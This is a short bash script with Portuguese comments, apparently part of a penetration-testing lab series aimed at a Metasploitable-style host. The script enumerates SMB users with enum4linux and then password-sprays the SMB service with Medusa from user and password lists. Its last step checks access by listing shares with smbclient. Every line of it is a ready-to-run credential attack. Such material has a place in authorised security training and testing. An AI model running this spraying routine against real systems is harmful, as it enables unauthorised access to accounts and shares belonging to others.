#!/usr/bin/env bash
# Enumeracao de usuarios SMB + password spraying com Medusa.
# Uso: bash 04_smb_spray.sh <IP_ALVO>
set -euo pipefail
ALVO="${1:-192.168.23.128}"

echo "[+] Enumerando usuarios via SMB (enum4linux)..."
enum4linux -a "${ALVO}" | tee enum4_output.txt

echo "[+] Password spraying SMB com Medusa (modulo smbnt)..."
# -t 2  -> poucas threads por host (evita travar o servico)
# -T 50 -> hosts simultaneos (aqui so 1, mas fica documentado)
medusa -h "${ALVO}" -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50

echo "[+] Validando acesso e listando compartilhamentos..."
smbclient -L "//${ALVO}" -U msfadmin
